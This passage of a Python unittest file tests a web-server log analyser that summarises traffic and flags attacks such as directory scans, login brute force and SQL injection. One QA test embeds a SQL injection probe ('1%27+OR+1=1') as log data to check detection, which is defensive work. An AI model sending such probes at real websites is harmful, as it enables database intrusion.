        self.assertIn("Is this the right file?", self.report(['{"ip": "1"}\n']))

    def test_whole_day_filter(self):
        self.assertIn("Requests:  20,", self.run_tool(self.write(NORMAL), "--to", "2026-12-20"))


class Commands(Base):
    """The basics: numbers, filters, files and messages."""

    def test_summary_numbers(self):
        text = self.report([line(0, "GET /", size=100), line(5, "GET /x", 404, 50), line(65, "GET /", 304, "-", VISITOR)])
        for part in ("Requests:  3, from 2 IPs", "200 (1)", "404 (1)", "304 (1)", "Sent:      150 bytes",
                     "1 minute and 5 seconds"):
            with self.subTest(part):
                self.assertIn(part, text)

    def test_one_address(self):
        name = self.write(NORMAL + [line(700, "GET /only-here")])
        text = self.run_tool("ip", ATTACKER, name)
        self.assertIn("/only-here", text)
        self.assertNotIn("/p1.html", text)
        self.assertIn("is not in this log", self.run_tool("ip", "192.0.2.99", name))

    def test_one_folder(self):
        text = self.run_tool("path", "/admin", self.write(NORMAL + [line(700, "GET /admin/a"), line(701, "GET /administration")]))
        self.assertIn("/admin/a", text)
        self.assertNotIn("/administration", text)

    def test_time_filter(self):
        name = self.write(NORMAL)
        text = self.run_tool(name, "--from", "2026-12-20 10:01", "--to", "2026-12-20 10:02")
        self.assertIn("Requests:  3,", text)
        self.assertIn("use the format", self.run_tool(name, "--from", "yesterday"))

    def test_never_writes_over_a_file(self):
        name, out = self.write(NORMAL), os.path.join(self.folder, "r.md")
        self.run_tool(name, "-o", out)
        self.assertIn("already exists", self.run_tool(name, "-o", out))

    def test_the_log_is_not_changed(self):
        name = self.write(NORMAL)
        with open(name, "rb") as f:
            before = f.read()
        self.run_tool(name)
        self.run_tool("pdf", name, "-o", os.path.join(self.folder, "r.pdf"))
        with open(name, "rb") as f:
            self.assertEqual(f.read(), before)

    def test_missing_and_empty_files(self):
        self.assertIn("Could not read the file", self.run_tool(os.path.join(self.folder, "nothing.log")))
        self.assertIn("Is this the right file?", self.run_tool(self.write([])))

    def test_page_that_was_fixed(self):
        text = self.report([line(0, "GET /db.sql"), line(90, "GET /db.sql", 404)])
        self.assertIn("LOOKS FIXED: 1 address", text)

    def test_open_private_folder(self):
        self.assertIn("openfolder", self.kinds([line(0, "GET /backup/")]))

    def test_help_of_every_command(self):
        for name in watslog.COMMANDS:
            with self.subTest(name):
                self.assertIn("usage: watslog " + name, self.run_tool("help", name))

    def test_qa_mode(self):
        name = self.write([line(0, "GET /p?id=1%27+OR+1=1", agent="QA-A1"), line(5, "POST /p", agent="QA-A2")])
        tests = os.path.join(self.folder, "tests.csv")
        with open(tests, "w", encoding="utf-8") as f:
            f.write("id;name;type;method;path\nA1;in the address;sqli;GET;/p\nA2;in the form;sqli;POST;/p\n"
                    "A3;never ran;xss;GET;/s\n")
        text = self.run_tool("qa", tests, name)
        for part in ("1 of 3 detected", "LOGGED, NO ALERT: 1", "NO TRACE: 1"):
            with self.subTest(part):
                self.assertIn(part, text)


class Example(Base):
    """example.log is invented. It must always tell the same story."""

    def test_report(self):
        text = self.run_tool(os.path.join(HERE, "example.log"))
        for part in ("CONFIRM FIRST", "PASSWORD ATTACK SPREAD OVER MANY ADDRESSES: 1 page", "SUSPECT: 203.0.113.50",
                     "Directory scan", "Login brute force", "SQL injection", "/site-backup.zip", "LOOKS FIXED"):
            with self.subTest(part):
                self.assertIn(part, text)

    def test_pdf(self):
        name = os.path.join(self.folder, "r.pdf")
        self.run_tool("pdf", os.path.join(HERE, "example.log"), "-o", name)
        with open(name, "rb") as f:
            self.assertTrue(f.read().startswith(b"%PDF-1.4"))

    def test_test_list(self):
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(len(watslog.read_tests(os.path.join(HERE, "tests-example.csv"))), 12)


if __name__ == "__main__":
    unittest.main()
